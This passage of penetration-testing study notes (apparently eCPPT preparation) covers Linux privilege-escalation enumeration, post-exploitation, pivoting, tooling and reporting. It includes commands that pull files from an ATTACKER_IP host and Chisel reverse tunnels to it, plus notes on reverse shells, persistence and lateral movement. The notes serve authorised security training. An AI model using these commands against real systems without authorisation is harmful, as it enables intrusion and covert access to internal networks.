rpm -V PACKAGE 2>/dev/null
```

- Package ownership identifies the package that supplied a file where metadata is available.
- Verification output is package-manager-specific; no output is not a universal integrity guarantee.
- Distribution maintainers may backport fixes without changing the upstream version string shown in a CVE.
- Check vendor advisories, changelogs and fixed package revisions before concluding that a system is vulnerable.

### Boot and kernel protection discovery

```bash
cat /proc/cmdline
command -v mokutil && mokutil --sb-state
cat /sys/kernel/security/lockdown 2>/dev/null
sysctl kernel.kptr_restrict kernel.dmesg_restrict 2>/dev/null
```

- Secure Boot, kernel lockdown and module-signature enforcement depend on firmware, boot chain, distribution and kernel configuration.
- Kernel command-line parameters may change security behaviour; interpret them with distribution documentation.
- Do not disable Secure Boot, lockdown, module signing or kernel hardening during an assessment.

### CVE validation sequence

1. Identify exact distribution and package revision.
2. Locate vendor advisory and fixed package version.
3. Confirm architecture, configuration prerequisites and mitigations.
4. Distinguish upstream version matching from vendor package status.
5. Reproduce only in an isolated lab when explicitly required.

### Next action

Record package source, exact revision, vendor advisory, patch status and evidence. Prefer supported security updates over exploit testing.

</details>

<details>
<summary>Module 25 — eCPPT decision-based Linux privilege-escalation workflow</summary>

### Phase 1 — Establish execution context

```bash
whoami
id
hostname
pwd
uname -a
cat /etc/os-release
ps -p 1 -o pid,comm,args
```

Record OS, architecture, kernel, current UID/GID, shell and whether the environment may be a container or chroot.

### Phase 2 — Determine the privilege boundary

```bash
grep -E '^(Uid|Gid|Groups|Cap(Inh|Prm|Eff|Bnd|Amb)|NoNewPrivs):' /proc/self/status
readlink /proc/self/ns/user
cat /proc/self/uid_map 2>/dev/null
```

UID 0 inside a user namespace is not automatically host root. Check UID mappings, namespace identity, capabilities, mounts and runtime context. If host root is confirmed, stop privilege-escalation attempts and proceed only with the authorised objective.

### Phase 3 — Identity and authorization

```bash
sudo -l
id
getent group
getfacl -p /path/to/relevant/file 2>/dev/null
```

Review exact sudo command, arguments, run-as identity, tags and relevant Defaults. Check privileged groups and the resources they actually control. Review polkit actions/rules and PAM only where relevant and in scope. Confirm effective access using ownership, mode, ACL and parent-directory permissions.

### Phase 4 — Privileged executables and execution environment

```bash
find / -xdev -type f \( -perm -4000 -o -perm -2000 \) -ls 2>/dev/null
getcap -r / 2>/dev/null
printf '%s\n' "$PATH" | tr ':' '\n'
```

Inspect special bits, file capabilities, package ownership, mount flags, executable dependencies, PATH, environment and dynamic-linker behaviour. Search other mounted filesystems separately when in scope.

### Phase 5 — Scheduled tasks and services

```bash
cat /etc/crontab 2>/dev/null
systemctl list-timers --all 2>/dev/null
systemctl list-units --type=service --state=running 2>/dev/null
```

Trace scheduler → execution identity → command → working directory → environment → executable → dependencies → inputs. Include cron, systemd, anacron, at and socket/path activation where present.

### Phase 6 — Filesystems, containers and local services

```bash
findmnt -o TARGET,SOURCE,FSTYPE,OPTIONS
cat /etc/fstab 2>/dev/null
ss -lntup
ss -lxnp
```

Review NFS/shared mounts, ownership, export policy and nosuid/noexec/nodev/ro/rw. Check container runtime sockets, group access, namespaces and host/container boundaries. Identify local-only services and Unix sockets, their owners and access controls.

### Phase 7 — Process, application and credential review

- Inspect relevant /proc/PID metadata, file descriptors and capability sets.
- Review service environment files and application configuration without dumping secrets.
- Check SSH effective configuration, key metadata, backups and relevant authentication evidence.
- Validate credentials only against the intended account/service and within scope.

### Phase 8 — Kernel and package assessment

```bash
uname -r
uname -m
cat /etc/os-release
```

Identify distribution package revision, vendor security status, affected/fixed versions, architecture, prerequisites and mitigations. Do not infer vulnerability from the upstream kernel version alone.

### Phase 9 — Verify and document

```bash
id
whoami
grep -E '^(Uid|Gid|Groups|CapEff|CapBnd):' /proc/self/status
```

Record before/after identity and exact evidence. A command executing successfully does not prove privilege escalation. Stop once the authorised objective is met.

### Decision tree

```txt
Initial shell
  |
  +-- UID 0? --------------------> verify host vs namespace/container root
  +-- sudo / group / ACL? -------> inspect exact authorization and access
  +-- polkit / privileged helper? -> inspect action, rule and PAM context
  +-- SUID / SGID / capability? -> inspect binary, mount and execution semantics
  +-- cron / systemd / PATH? ----> trace privileged execution chain
  +-- container / NFS / mount? --> inspect boundary and effective identity mapping
  +-- process / socket / app? ---> inspect owner, config, inputs and permissions
  +-- credentials? --------------> validate only within authorised scope
  +-- kernel/package? -----------> verify vendor fix, prerequisites and mitigations
  +-- no evidence ---------------> document visibility limits; broaden targeted checks
```

This is an evidence-led investigation order, not a rigid checklist. Follow strong leads, avoid unnecessary exploit attempts and record why each branch was included or excluded.

</details>

<details>
<summary>Module 26 — Troubleshooting and common mistakes</summary>

### Command not found

```bash
command -v getcap
command -v ss
command -v systemctl
cat /etc/os-release
```

If missing, identify distribution and package manager. On Debian/Kali, getcap is commonly provided by libcap2-bin; ss is provided by iproute2. Package names vary by distribution.

### Permission denied

- Record the exact path and operation.
- Check parent directories with namei -l.
- Check owner/mode with stat.
- Determine whether the account is expected to have access.
- During initial investigation, do not hide every error; errors explain visibility limits.

### Empty output

- Confirm syntax.
- Check whether the tool is installed.
- Check whether the feature exists on this distribution.
- Check whether the current user can see the resource.
- Try a targeted path rather than repeating a broad scan.

### systemctl does not work

The host may not use systemd, or may be inside a container/chroot. Check process 1:

```bash
ps -p 1 -o pid,comm,args
```

### Search output too large

Use a bounded directory, file type, depth, and filename pattern. Save output and narrow it with grep, awk, or sort. Avoid dumping entire logs or home directories without a reason.

### Common technical mistakes

- Treating /etc/passwd as a file containing password hashes.
- Assuming every SUID binary is exploitable.
- Treating every capability as equivalent to root.
- Assuming an empty sudo -l result means sudo is absent.
- Treating a listening port as remotely reachable without checking bind address and network path.
- Assuming a kernel version alone proves a CVE.
- Accepting automated tool colour output as a confirmed vulnerability.
- Forgetting to verify effective identity after a privilege test.

</details>

<details>
<summary>Module 27 — Final quick reference and reporting template</summary>

### Objective

Provide a compact lookup for commands and a repeatable structure for recording evidence-backed findings.

### Command quick reference

| Goal | Command |
| --- | --- |
| Current user / UID / groups | whoami; id |
| OS / kernel / architecture | cat /etc/os-release; uname -a |
| Process 1 / init | ps -p 1 -o pid,comm,args |
| Network interfaces / routes | ip -brief address; ip route |
| Listening TCP/UDP | ss -lntup |
| Unix sockets | ss -lxnp |
| Processes | ps auxww (implementation-dependent) |
| Sudo policy | sudo -l |
| Polkit actions | pkaction --verbose (if installed) |
| SUID / SGID | find / -xdev -type f \\( -perm -4000 -o -perm -2000 \\) -ls 2>/dev/null |
| File capabilities | getcap -r / 2>/dev/null |
| Process capabilities | grep Cap /proc/PID/status |
| ACL | getfacl -p PATH |
| File and path metadata | stat FILE; namei -l PATH |
| Mounts/options | findmnt -o TARGET,SOURCE,FSTYPE,OPTIONS |
| Cron / timers | cat /etc/crontab; systemctl list-timers --all |
| Effective SSH config | `sshd -T`; context-specific: `sshd -T -C user=USER,host=HOST,addr=CLIENT_IP` (replace all placeholders) |
| LSM status | cat /sys/kernel/security/lsm |
| NoNewPrivs | grep NoNewPrivs /proc/self/status |
| Firewall | nft list ruleset (where permitted) |
| Authentication logs | journalctl -u ssh --since today (unit name varies) |

### Finding documentation template

```txt
Finding:
Host / asset:
Scope reference:
Current user / UID / GID:
Host or container context:
Command executed:
Relevant output:
File / service / process:
Owner, mode, ACL and mount:
Why it is interesting:
Prerequisites:
Validation performed:
Effective result:
Impact:
Limitations / visibility:
Evidence location:
Recommended remediation:
```

### Quality rule

A useful pentest note should answer:

1. What was checked?
2. Why was it checked?
3. What did the output mean?
4. What condition determines the next step?
5. How was the result verified?
6. What evidence supports the conclusion?
7. What are the limitations and remediation?

</details>

<details>
<summary>Module 28 — Script quality, evidence handling and remediation</summary>

### Script quality checklist

Before using or sharing a helper:

- Run `bash -n ./script.sh` to check Bash syntax.
- Run ShellCheck where available; review warnings rather than suppressing them blindly.
- Test in a disposable Debian/Kali VM and a minimal BusyBox environment where practical.
- Check missing-tool handling, non-zero exit statuses, interrupted execution and permission-denied output.
- Confirm temporary/report files use restrictive permissions and predictable cleanup behaviour.
- Confirm no secrets are printed and no target configuration is modified.
- Document GNU-specific options and BusyBox/POSIX alternatives.
- Keep output bounded, timestamped and attributable to host and user context.
- Treat syntax validation as distinct from runtime testing and portability validation.

### Evidence handling

- Preserve raw output securely; create a redacted copy for reports.
- Record command, timestamp, host, user, tool version and relevant exit status.
- Do not include private keys, passwords, tokens or unnecessary personal data.
- Distinguish observed fact, inference, hypothesis and confirmed impact.
- Record failed commands and visibility limitations when they affect confidence.

### Remediation principles

| Finding | Defensive action |
| --- | --- |
| Excessive sudo rights | Apply least privilege; constrain commands/arguments; review Defaults and logging |
| Risky polkit authorization | Restrict actions and subjects; remove broad rules; review authorization changes |
| Unnecessary SUID/SGID | Remove unnecessary special bits; retain vendor defaults and monitor integrity |
| Risky capabilities | Remove unneeded capabilities; restrict ownership and execution |
| Writable privileged task dependency | Make scripts/configs root-owned and non-writable by untrusted users; use absolute paths |
| Unsafe service configuration | Harden unit files, drop-ins, environment files, working directories and service identity |
| Weak service sandboxing | Apply least privilege, capability bounding, filesystem restrictions and syscall filters compatible with the service |
| Runtime socket exposed broadly | Restrict socket/group access; separate untrusted users from runtime administration |
| NFS export too permissive | Use root squashing, read-only where possible, client restrictions and least privilege |
| Weak ACL/mount settings | Correct ACLs and mount options; review shared directories |
| Exposed credentials | Rotate affected secrets, restrict access, remove from logs/backups and review use |
| Missing MAC/seccomp policy | Deploy and test an appropriate AppArmor/SELinux/seccomp policy |
| Kernel/package vulnerability | Apply vendor security updates and verify the fixed package revision |

### Final reporting standard

A finding is ready to report only when the affected asset and scope are clear, the condition is supported by evidence, impact is explained without exaggeration, prerequisites and limitations are stated, sensitive values are redacted, and remediation is actionable.

</details>

## Reference material

- [GNU Bash Reference Manual](https://www.gnu.org/software/bash/manual/bash.html) — shell syntax, quoting, pipelines, conditionals, and command substitution.
- [Bash conditional constructs](https://www.gnu.org/software/bash/manual/html_node/Conditional-Constructs.html) — if, elif, else, and case behaviour.
- [Linux man-pages — capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html) — Linux capability model.
- [sudoers manual](https://www.sudo.ws/docs/man/sudoers.man/) — sudo policy and permitted command semantics.
- [OWASP WSTG v4.2](https://wstg.owasp.org/v4.2/) — web application testing methodology.
- [OWASP WSTG-INPV-12 — Command Injection](https://wstg.owasp.org/v4.2/4-Web_Application_Security_Testing/07-Input_Validation_Testing/12-Testing_for_Command_Injection/) — web input reaching OS command execution.
- [GTFOBins](https://gtfobins.github.io/) — Unix binary behaviour in Sudo, SUID, and capability contexts.
- [PEASS-ng](https://github.com/peass-ng/PEASS-ng) — automated privilege-escalation enumeration.
- [pspy](https://github.com/DominicBreuker/pspy) — process monitoring for Linux.
- [Linux kernel documentation](https://docs.kernel.org/) — kernel behaviour and documentation.
- [No New Privileges flag](https://docs.kernel.org/userspace-api/no_new_privs.html) — execve privilege restrictions.
- [Linux Security Modules](https://docs.kernel.org/admin-guide/LSM/index.html) — LSM framework and policy modules.
- [systemd.exec](https://www.freedesktop.org/software/systemd/man/latest/systemd.exec.html) — service sandboxing, capabilities and filesystem restrictions.
- [Ubuntu privilege restriction](https://documentation.ubuntu.com/security/security-features/privilege-restriction/) — AppArmor, cgroups, capabilities and seccomp overview.
- [OpenSSH sshd\_config](https://man.openbsd.org/sshd_config) — effective SSH server configuration and Match rules.

> **Study principle:** Never memorise a command without understanding its output. The command finds a lead; your interpretation determines the next test; verification turns the lead into evidence.

</details>

## Linux Module 09: Post-Exploitation and Internal Enumeration

<details>
<summary>Expand module notes — 09 — Linux Post-Exploitation & Internal Enumeration</summary>

**Related concepts:** [05 — Linux Credential Attacks & Secrets](#linux-module-05-credential-attacks-and-secrets) · [06 — Linux Privilege Escalation](#linux-module-06-privilege-escalation) · [10 — Linux Pivoting & Tunneling](#linux-module-10-pivoting-and-tunneling) · [11 — Linux Automation & Tooling](#linux-module-11-automation-and-tooling) · [12 — Linux Assessment Workflow](#linux-module-12-assessment-workflow)

> **Format:** commands first. Explanation = flags/options only.

<details>
<summary>Linux — Current User</summary>

```bash
whoami
id
hostname
```

- `id` → shows UID, GID and group memberships.

</details>

<details>
<summary>Linux — Network</summary>

```bash
ip addr
ip route
ss -lntup
```

- `ip addr` → displays interfaces and addresses.
- `ip route` → displays routing information.
- `ss -lntup` → shows listening TCP/UDP sockets and owning processes.

</details>

<details>
<summary>Linux — Internal Host Reachability</summary>

```bash
ip route
ping -c 1 INTERNAL_IP
nc -vz INTERNAL_IP PORT
```

- `-c 1` → sends one ICMP echo request.
- `-v` → verbose output.
- `-z` → checks a TCP port without sending application data.

</details>

<details>
<summary>Process Enumeration — Linux</summary>

```bash
ps auxww
```

- `a` → terminal-associated processes.
- `u` → user-oriented format.
- `x` → includes processes without terminals.
- `ww` → keeps long command lines visible.

</details>

<details>
<summary>Evidence Commands</summary>

```bash
whoami
id
hostname
```

```shell
whoami
whoami /all
hostname
```

Use these at the point where you need a clean proof of current identity/privilege.

</details>

<details>
<summary>Internal Enumeration Order</summary>

```txt
whoami/id
→ hostname
→ interfaces
→ routes
→ listeners
→ reachable hosts
→ internal services
→ credentials/configuration
→ pivot if required
```

</details>

# Practical Post-Exploitation Paths

> **Goal:** determine where you are, what you can reach, what credentials exist, and whether another internal target is worth investigating.

<details>
<summary></summary>

1. Identity

```bash
whoami
id
hostname
```

**Expected:** user, groups and hostname.

**Next:** network enumeration.

</details>

<details>
<summary></summary>

2. Network

```bash
ip addr
ip route
ss -lntup
```

- `ip addr` → interfaces/addresses.
- `ip route` → routing table.
- `ss -lntup` → listening TCP/UDP sockets and owning processes.

**Expected:** interfaces, routes and internal services.

**If another subnet is visible:** move to the pivoting module.

</details>

<details>
<summary></summary>

4. Credentials / Configuration

```txt
user files
→ application configuration
→ environment variables
→ service configuration
→ saved credentials
```

**Expected:** a new credential or service relationship.

**If nothing useful:** continue internal host/service enumeration.

</details>

<details>
<summary></summary>

5. Proof

```txt
current user
→ current groups/privileges
→ hostname
→ target reached
→ evidence captured
```

**If the current host provides no new path:** stop and return to the last known attack surface rather than continuing random commands.

</details>

# eCPPT Coverage Upgrade — Shells, File Transfer, Persistence

<details>
<summary>Shell Triage</summary>

```txt
shell obtained
→ whoami/id
→ hostname
→ determine OS
→ determine shell
→ check interactivity
→ stabilize if needed
→ continue local enumeration
```

</details>

<details>
<summary>Linux File Transfer</summary>

Tester:

```bash
python3 -m http.server 8000
```

Target:

```bash
curl http://ATTACKER_IP:8000/file -o /tmp/file
wget http://ATTACKER_IP:8000/file -O /tmp/file
```

- `-o` → writes curl output to the specified file.
- `-O` → saves wget output using the supplied filename.

</details>

<details>
<summary>Reverse Shell Troubleshooting</summary>

```txt
listener
→ correct interface/IP?
→ correct port?
→ target can reach attacker?
→ payload matches OS/architecture?
→ shell actually executed?
→ callback blocked?
```

</details>

<details>
<summary>Persistence — Lab Only</summary>

### Linux

```txt
authorized persistence point
→ SSH keys / cron / service
→ verify execution context
→ test reconnect
→ remove persistence after lab
```

Persistence is included for eCPPT knowledge coverage; never use it outside the authorized engagement scope.

</details>

<details>
<summary>Credential Extraction → Lateral Movement</summary>

```txt
new credential
→ identify account/context
→ identify reachable host
→ test SSH, FTP, SMB/Samba or an exposed application service as appropriate
→ new shell
→ enumerate again
```

</details>

<details>
<summary>Post-Exploitation Stop Condition</summary>

When a host produces no new credentials, privilege path, internal route, service, or evidence, stop and return to the attack graph. Do not keep running random commands.

</details>

<details>
<summary>Tool Notes — Post-Exploitation</summary>

**Tool: LinPEAS**  
**Information:** Collects host configuration leads that guide further local enumeration.  
**Comment:** Use only after obtaining an authorized lab shell; save results and verify them with native commands before acting.  
**Install/use if missing:** Follow the official PEASS-ng release instructions for the matching operating system, transfer the script through the lab’s allowed channel, and verify the source before execution.

**Tool: Python HTTP server**  
**Information:** Serves files from the current directory so a lab host can retrieve a test file; terminal output shows incoming requests.  
**Comment:** Start it from a dedicated transfer directory and stop it when the transfer is complete. Keep it bound to the lab interface where possible.  
**Install if missing in Kali:**

```bash
sudo apt update
sudo apt install -y python3
python3 --version
```

</details>

<details>
<summary>Quick Explanations</summary>

- **Post-exploitation:** What you do after gaining an authorized lab shell: identify the account and host, inspect network access, and record evidence.
- **Lateral movement:** Using access on one lab system to reach another in-scope system. Re-check scope and credentials before every new host.
- **Persistence:** A way to keep access after a restart or session ends. In these notes, study the concept only; do not create persistence outside a lab that explicitly permits it.

</details>

<details>
<summary>Tool Quick Guide</summary>

- **whoami / id** — Show the current account and its groups/IDs. Run these first so you know whose permissions the shell has.
- **ip addr / ip route / ip neigh** — Show Linux interfaces, routes and neighbour entries. Use them to map the host’s network position and reachable lab subnets.
- **ss / netstat** — Show network connections and listening services. Use them to learn what the current host can reach or is serving.
- **ps** — Lists running Linux processes. Use it with `ps auxww` to identify services and processes worth investigating.
- **Python HTTP server + curl/wget** — One side serves a file and the other downloads it. Use only for permitted lab transfers and stop the server afterward.

</details>

</details>

## Linux Module 10: Pivoting and Tunneling

<details>
<summary>Expand module notes — 10 — Linux Pivoting & Tunneling</summary>

**Related concepts:** [09 — Linux Post-Exploitation & Internal Enumeration](#linux-module-09-post-exploitation-and-internal-enumeration) · [11 — Linux Automation & Tooling](#linux-module-11-automation-and-tooling) · [12 — Linux Assessment Workflow](#linux-module-12-assessment-workflow)

> **Format:** copy the command, replace placeholders, then verify the tunnel. Explanation = flags/options only.

<details>
<summary>SSH Local Port Forward</summary>

```bash
ssh -L 8080:INTERNAL_HOST:80 user@PIVOT
```

- `-L` → creates a local port forward.
- `8080` → local listening port.
- `INTERNAL_HOST:80` → destination reachable from the SSH host.
- `user@PIVOT` → SSH account and pivot host.

Then access:

```bash
curl http://127.0.0.1:8080
```

- `127.0.0.1:8080` → connects to the local forwarded port.

</details>

<details>
<summary>SSH Dynamic SOCKS Proxy</summary>

```bash
ssh -D 1080 user@PIVOT
```

- `-D` → creates a local SOCKS proxy.
- `1080` → local SOCKS listening port.

</details>

<details>
<summary>SSH Dynamic Proxy Without a Shell</summary>

```bash
ssh -N -D 1080 user@PIVOT
```

- `-N` → does not execute a remote command.
- `-D` → creates the SOCKS proxy.

</details>

<details>
<summary>Proxychains + Nmap</summary>

```bash
proxychains nmap -sT -Pn INTERNAL_TARGET
```

- `proxychains` → routes supported application traffic through the configured proxy.
- `-sT` → TCP connect scan.
- `-Pn` → skips host discovery and treats the target as online.

</details>

<details>
<summary>Proxychains + Curl</summary>

```bash
proxychains curl http://INTERNAL_TARGET
```

- `proxychains` → sends the supported connection through the configured proxy.
- `curl` → makes the HTTP request.

</details>

<details>
<summary>Chisel — Server</summary>

```bash
chisel server --reverse --port 8000
```

- `server` → starts Chisel in server mode.
- `--reverse` → enables reverse tunneling.
- `--port 8000` → server listening port.

</details>

<details>
<summary>Chisel — Reverse SOCKS</summary>

```bash
chisel client ATTACKER_IP:8000 R:socks
```

- `client` → starts Chisel client mode.
- `ATTACKER_IP:8000` → Chisel server address.
- `R:socks` → creates a reverse SOCKS listener on the server side.

</details>

<details>
<summary>Chisel — Reverse Port Forward</summary>

```bash
chisel client ATTACKER_IP:8000 R:8080:INTERNAL_HOST:80
```

- `R:` → creates the listener on the remote/server side.
- `8080` → server-side listening port.
- `INTERNAL_HOST:80` → destination reached through the client/pivot.

</details>

<details>
<summary>Verify a Tunnel</summary>

```bash
nc -vz 127.0.0.1 8080
curl http://127.0.0.1:8080
```

- `-v` → verbose output.
- `-z` → port check without sending application data.

</details>

<details>
<summary>Pivot Checklist</summary>

```txt
ip addr
→ ip route
→ ip neigh
→ identify internal subnet
→ choose SSH/Chisel
→ establish tunnel
→ test one known port
→ enumerate internal target
```

</details>

# Practical Pivot Decision Tree

> **Use the commands above as the execution reference.**

<details>
<summary>Choose the Method</summary>

```txt
Need one internal service
→ local port forward

Need access to several internal destinations
→ SOCKS proxy

Direct SSH is unavailable
→ use an authorized alternative tunnel
```

</details>

<details>
<summary>Validation Order</summary>

```txt
1. Identify internal subnet/host
2. Establish tunnel
3. Test ONE known internal port
4. Confirm the response
5. Enumerate the internal target
6. Expand the tunnel only if necessary
```

**Expected:** one known internal service responds through the tunnel.

**If it fails:** verify pivot connectivity → tunnel direction → listening port → destination reachability → then try the next tunneling method.

</details>

<details>
<summary>Stop Condition</summary>

If the tunnel works but the internal target gives no useful information, record it and return to the internal enumeration results instead of repeatedly changing tunnel settings.

</details>

# eCPPT Coverage Upgrade — Multi-Hop Pivoting

<details>
<summary>Pivot Mapping</summary>

```bash
ip addr
ip route
ip neigh
ss -lntup
```

- `ip addr` → identifies interfaces and assigned addresses.
- `ip route` → identifies connected and routed networks.
- `ip neigh` → shows the neighbour table (ARP/NDP entries).
- `ss -lntup` → identifies listening TCP/UDP sockets and owning processes where permitted.

```txt
interface → route → reachable subnet → listening service → tunnel choice
```

</details>

<details>
<summary>One Service</summary>

```txt
Need one internal HTTP/HTTPS, SSH, SMB/Samba, NFS or database service
→ create a local port forward to that exact host:port
→ test localhost:forwarded_port
→ enumerate only the identified service
```

</details>

<details>
<summary>Many Services</summary>

```txt
Need multiple internal destinations
→ SOCKS proxy
→ configure proxychains correctly
→ test one known service
→ enumerate internal hosts
```

</details>

<details>
<summary>Multi-Hop</summary>

```txt
ATTACKER
  ↓
PIVOT 1
  ↓
PIVOT 2
  ↓
INTERNAL NETWORK
```

At every hop:

```txt
verify route
→ verify tunnel
→ test one known port
→ only then scan/enumerate
```

</details>

<details>
<summary>Pivot Troubleshooting</summary>

```txt
Tunnel created but no response
→ is pivot connected?
→ is destination reachable FROM pivot?
→ is forwarding direction correct?
→ is local listener active?
→ is proxy configuration correct?
→ test with a single known TCP port
```

</details>

<details>
<summary>Pivot Stop Condition</summary>

Do not expand a tunnel until the current path proves useful. A working tunnel is not automatically a useful attack path.

</details>

<details>
<summary>Tool Notes — Pivoting & Tunneling</summary>

**Tool: SSH**  
**Information:** Establishes a remote session or forwards a local/dynamic port through an authorized pivot host.  
**Comment:** Use only when the lab provides SSH access; verify the forward with one known internal service before scanning further.  
**Install if missing in Kali:**

```bash
sudo apt update
sudo apt install -y openssh-client
command -v ssh
```

**Tool: Proxychains**  
**Information:** Routes supported TCP client connections through a configured proxy chain; command output shows whether the proxied connection succeeded.  
**Comment:** Configure the SOCKS endpoint created for the lab, then test one known service before using it for further authorized enumeration.  
**Install if missing in Kali:**

```bash
sudo apt update
sudo apt install -y proxychains4
command -v proxychains4
```

**Tool: Chisel**  
**Information:** Creates a TCP tunnel or SOCKS proxy between the lab pivot and tester.  
**Comment:** Use only when the lab setup permits tunneling; confirm the server/client direction and test a single known service.  
**Install if missing:** Use Kali’s package if available:

```bash
sudo apt update
sudo apt install -y chisel
command -v chisel
``
```

</details>

<details>
<summary>Quick Explanations</summary>

- **Port forwarding:** Carries traffic for one chosen service through an SSH connection, so a local port can reach that service on the internal lab network.
- **SOCKS proxy:** A general-purpose relay that lets supported tools send TCP connections through the pivot. It does not automatically route every program or UDP traffic.
- **Pivoting:** Using an authorized lab host you can reach as a route to another in-scope network. First verify one known service, then continue enumeration.

</details>

<details>
<summary>Tool Quick Guide</summary>

- **SSH local forwarding (****`-L`****)** — Carries traffic for one internal service through SSH and exposes it on a local port. Use it when you need one specific service.
- **SSH dynamic forwarding (****`-D`****)** — Creates a local SOCKS proxy through SSH. Use it when several TCP tools need to reach different internal hosts.
- **Proxychains** — Starts a supported program with its connections sent through a configured proxy. Use it with the SOCKS address created for the lab.
- **Chisel** — Creates a tunnel or SOCKS proxy when SSH forwarding is unavailable or the lab calls for it. Confirm which side listens and which side connects.
- **nc -vz** — Makes a simple connection check to a host and port. Use it to verify one tunnel destination before broader enumeration.

</details>

</details>

## Linux Module 11: Automation and Tooling

<details>
<summary>Expand module notes — 11 — Linux Automation & Tooling</summary>

**Related concepts:** [01 — Reconnaissance & OSINT](#linux-module-01-reconnaissance-and-osint) · [02 — Scanning & Service Enumeration](#linux-module-02-scanning-and-service-enumeration) · [09 — Linux Post-Exploitation & Internal Enumeration](#linux-module-09-post-exploitation-and-internal-enumeration) · [12 — Linux Assessment Workflow](#linux-module-12-assessment-workflow)

> **Format:** tool command + flag explanation. No tool theory.

<details>
<summary>Nmap Output for Later Parsing</summary>

```bash
nmap -sC -sV TARGET -oA nmap/target
```

- `-sC` → default NSE scripts.
- `-sV` → service/version detection.
- `-oA` → saves normal, XML and grepable output.

</details>

<details>
<summary>RustScan → Nmap</summary>

```bash
rustscan -a TARGET -- -sC -sV
```

- `-a` → target address.
- `--` → passes everything after it to Nmap.
- `-sC` → default NSE scripts.
- `-sV` → service/version detection.

</details>

<details>
<summary>FFUF with Output</summary>

```bash
ffuf -u http://TARGET/FUZZ -w WORDLIST -o ffuf.json -of json
```

- `-u` → target URL with `FUZZ` replacement point.
- `-w` → wordlist.
- `-o` → output file.
- `-of json` → JSON output format.

</details>

<details>
<summary>Gobuster with Output</summary>

```bash
gobuster dir -u http://TARGET -w WORDLIST -o gobuster.txt
```

- `dir` → directory enumeration mode.
- `-u` → target URL.
- `-w` → wordlist.
- `-o` → output file.

</details>

<details>
<summary>Feroxbuster with Output</summary>

```bash
feroxbuster -u http://TARGET -w WORDLIST -o ferox.txt
```

- `-u` → target URL.
- `-w` → wordlist.
- `-o` → output file.

</details>

<details>
<summary>Searchsploit</summary>

```bash
searchsploit SERVICE VERSION
```

- `SERVICE VERSION` → search terms used against the local exploit index.

```bash
searchsploit -m EXPLOIT_ID
```

- `-m` → copies the selected exploit to the current directory.

</details>

<details>
<summary>AutoRecon</summary>

```bash
autorecon TARGET
```

- `TARGET` → IP address or hostname to enumerate.

</details>

<details>
<summary>Save Terminal Output</summary>

```bash
command | tee output.txt
```

- `|` → sends command output to another command.
- `tee` → writes output to a file while also displaying it.

</details>

<details>
<summary>Run a Command and Save Errors</summary>

```bash
command > output.txt 2>&1
```

- `>` → redirects standard output to a file.
- `2>&1` → sends standard error to the same destination as standard output.

</details>

<details>
<summary>Useful Automation Rule</summary>

```txt
Automate discovery
→ save output
→ filter results
→ manually verify
→ run the next targeted command
```

</details>

# Practical Automation Paths

> **Automation is for finding leads, not replacing validation.**

<details>
<summary></summary>

1. Fast Discovery

```txt
Fast scanner
→ save output
→ identify open ports
→ run targeted Nmap/service enumeration
```

**Expected:** a clean list of candidate ports.

**If output is noisy:** reduce scope and run targeted scans.

</details>

<details>
<summary></summary>

2. Web Discovery

```txt
Gobuster / FFUF / Feroxbuster
→ save results
→ remove obvious noise
→ inspect interesting paths manually
→ validate with curl/browser/Burp
```

**Expected:** directories, files, parameters or endpoints worth testing.

**If results are empty:** change wordlist/extensions/status filters rather than assuming the application has no attack surface.

</details>

<details>
<summary></summary>

3. Exploit Search

```txt
Service + version
→ Searchsploit
→ inspect candidate exploit
→ verify version/requirements
→ test only the matching candidate
→ if mismatch → return to enumeration
```

</details>

<details>
<summary></summary>

4. Enumeration Scripts

```txt
Run automation
→ identify high-value finding
→ reproduce manually
→ validate
→ record evidence
```

**Expected:** automation narrows the search space.

</details>

<details>
<summary></summary>

5. Output Discipline

```bash
command | tee output.txt
```

- `|` → sends output to the next command.
- `tee` → displays output while saving it to a file.

**Rule:** every automated scan should produce saved output that can be reviewed later.

</details>

# eCPPT Coverage Upgrade — Tooling Setup & Validation

<details>
<summary>Tool Availability Check</summary>

```bash
command -v nmap ffuf gobuster feroxbuster sqlmap hydra john hashcat msfconsole
```

- `command -v` → shows the executable path when a command is available.

If a tool is missing:

```txt
Kali package available?
→ apt search PACKAGE
→ apt install PACKAGE
```

For third-party tools, use the project's official installation documentation and verify the installed binary before using it in a lab.

</details>

<details>
<summary>Tool Choice</summary>

```txt
Need broad network discovery
→ Nmap / RustScan

Need web paths
→ FFUF / Gobuster / Feroxbuster

Need exploit research
→ Searchsploit

Need framework-based validation
→ Metasploit

Need password/hash auditing in an authorised lab
→ Hydra / John the Ripper / Hashcat

Need Linux host enumeration
→ LinPEAS / pspy, then verify findings manually

Need repeatable end-to-end collection
→ AutoRecon
```

</details>

<details>
<summary>Automation Does Not Replace Manual Testing</summary>

```txt
automated finding
→ understand what it means
→ reproduce manually
→ confirm version/configuration
→ capture evidence
→ exploit only if confirmed
```

</details>

<details>
<summary>Output Naming</summary>

Use a consistent lab workspace:

```txt
TARGET/
├── nmap/
├── web/
├── creds/
├── loot/
├── screenshots/
└── notes.txt
```

This makes reporting and attack-path reconstruction much easier.

</details>

<details>
<summary>Common Tool Failures</summary>

```txt
command not found
→ install/verify PATH

permission denied
→ check current user/permissions

no results
→ verify target/URL/port/wordlist/filter

too much output
→ save output and narrow the scan

exploit mismatch
→ return to exact version/configuration validation
```

</details>

<details>
<summary>Tool Notes — Automation & Tooling</summary>

**Tool: RustScan**  
**Information:** Quickly reports candidate open ports and can pass them to Nmap for deeper identification.  
**Comment:** Use as an initial lead generator on an in-scope lab host; confirm results with Nmap before service-specific testing.  
**Install if missing in Kali:**

```bash
sudo apt update
sudo apt install -y rustscan
command -v rustscan
```

**Tool: Feroxbuster**  
**Information:** Finds candidate web paths and reports response status and size clues.  
**Comment:** Use against an authorized web target after recording its default response; manually review results and filter only confirmed noise.  
**Install if missing in Kali:**

```bash
sudo apt update
sudo apt install -y feroxbuster
command -v feroxbuster
```

**Tool: AutoRecon**  
**Information:** Runs service-specific enumeration commands and saves their output in a results directory.  
**Comment:** Use for broad lab enumeration, then review the saved files and manually verify findings.  
**Install if missing:** Check Kali’s package list first:

```bash
apt-cache policy autorecon
```

If a candidate is available:

```bash
sudo apt update
sudo apt install -y autorecon
command -v autorecon
```

</details>

<details>
<summary>Quick Explanations</summary>

- **Automation output:** A scanner’s findings are candidate leads, not confirmed vulnerabilities. Reproduce the relevant check manually and verify it before acting.
- **RustScan:** Quickly checks many TCP ports and can hand them to Nmap. Use Nmap’s service/version scan to understand what is listening.
